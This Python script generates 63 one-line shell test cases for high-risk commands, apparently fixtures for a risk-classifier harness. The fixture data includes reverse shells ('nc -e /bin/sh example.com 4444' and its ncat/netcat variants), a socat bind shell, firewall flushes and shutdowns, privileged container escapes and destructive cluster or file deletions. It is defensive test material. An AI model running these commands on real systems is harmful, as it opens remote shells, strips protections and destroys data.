import sys
from pathlib import Path

# Top quartile of TOP_250_COMMANDS by catalog base_risk, with ties resolved by
# catalog order. Keep this manifest and generator test-covered by
# tests/qemu_harness_coverage.rs.
HERE = Path(__file__).resolve().parent
NAMES = [line.strip() for line in (HERE / "top_risk_commands.txt").read_text().splitlines() if line.strip()]
assert len(NAMES) == 63, len(NAMES)

SCRIPTS = {
    "bfg": "bfg --delete-files id_rsa /tmp/repo",
    "git-filter-repo": "git-filter-repo --force",
    "iptables": "iptables -F",
    "ip6tables": "ip6tables -F",
    "nft": "nft flush ruleset",
    "ufw": "ufw disable",
    "firewall-cmd": "firewall-cmd --panic-on",
    "fail2ban-client": "fail2ban-client stop",
    "ssh": "ssh -J jump@example.com deploy@prod",
    "mosh": "mosh --server=ssh example.com",
    "nc": "nc -e /bin/sh example.com 4444",
    "ncat": "ncat --exec /bin/sh example.com 4444",
    "netcat": "netcat -e /bin/sh example.com 4444",
    "socat": "socat TCP-LISTEN:8080 EXEC:/bin/sh",
    "scp": "scp -r dir user@example.com:/dest/",
    "sftp": "sftp -r user@example.com",
    "ssh-copy-id": "ssh-copy-id -f user@example.com",
    "ssh-keyscan": "ssh-keyscan example.com",
    "rsync": "rsync --delete -a user@example.com:/srv/ ./",
    "rclone": "rclone delete remote:bucket",
    "nmap": "nmap -sS 192.0.2.1",
    "masscan": "masscan --rate 1000 192.0.2.0/24",
    "rustscan": "rustscan -a 192.0.2.1",
    "caddy": "caddy run --config /etc/caddy/Caddyfile",
    "nginx": "nginx -s reload",
    "haproxy": "haproxy -f /etc/haproxy/haproxy.cfg",
    "traefik": "traefik --configFile /etc/traefik/traefik.yml",
    "docker": "docker run --privileged --pid=host alpine sh",
    "docker-compose": "docker-compose down",
    "podman": "podman run --privileged alpine sh",
    "podman-compose": "podman-compose down",
    "buildah": "buildah bud -t local/image .",
    "skopeo": "skopeo copy docker://example.com/a docker://example.com/b",
    "nerdctl": "nerdctl run --privileged alpine sh",
    "crictl": "crictl rm -f container",
    "ctr": "ctr images rm docker.io/library/alpine:latest",
    "runc": "runc delete container",
    "crun": "crun delete container",
    "kubectl": "kubectl delete pod demo",
    "helm": "helm uninstall release",
    "helmfile": "helmfile destroy",
    "k9s": "k9s",
    "kubectx": "kubectx prod",
    "kubens": "kubens default",
    "kustomize": "kustomize build .",
    "minikube": "minikube delete",
    "kind": "kind delete cluster",
    "k3s": "k3s server",
    "k3d": "k3d cluster delete demo",
    "eksctl": "eksctl delete cluster --name demo",
    "istioctl": "istioctl install --set profile=default",
    "linkerd": "linkerd uninstall",
    "argocd": "argocd app delete demo",
    "flux": "flux uninstall --silent",
    "velero": "velero backup create demo",
    "stern": "stern pod",
    "kubeseal": "kubeseal --fetch-cert",
    "skaffold": "skaffold delete",
    "tilt": "tilt down",
    "ko": "ko delete -f deployment.yaml",
    "virsh": "virsh destroy demo",
    "virt-install": "virt-install --name demo --memory 512 --disk size=1",
    "qemu-img": "qemu-img convert -f qcow2 -O raw disk.qcow2 disk.raw",
}
assert set(NAMES) == set(SCRIPTS), (set(NAMES) - set(SCRIPTS), set(SCRIPTS) - set(NAMES))

root = Path(sys.argv[1] if len(sys.argv) > 1 else "top-risk-cases")
root.mkdir(parents=True, exist_ok=True)
for p in root.glob("static_top_risk_*.sh"):
    p.unlink()
for i, name in enumerate(NAMES):
    (root / f"static_top_risk_{i:03d}_{name}.sh").write_text(SCRIPTS[name] + "\n")
print("top_risk_cases=", len(NAMES))
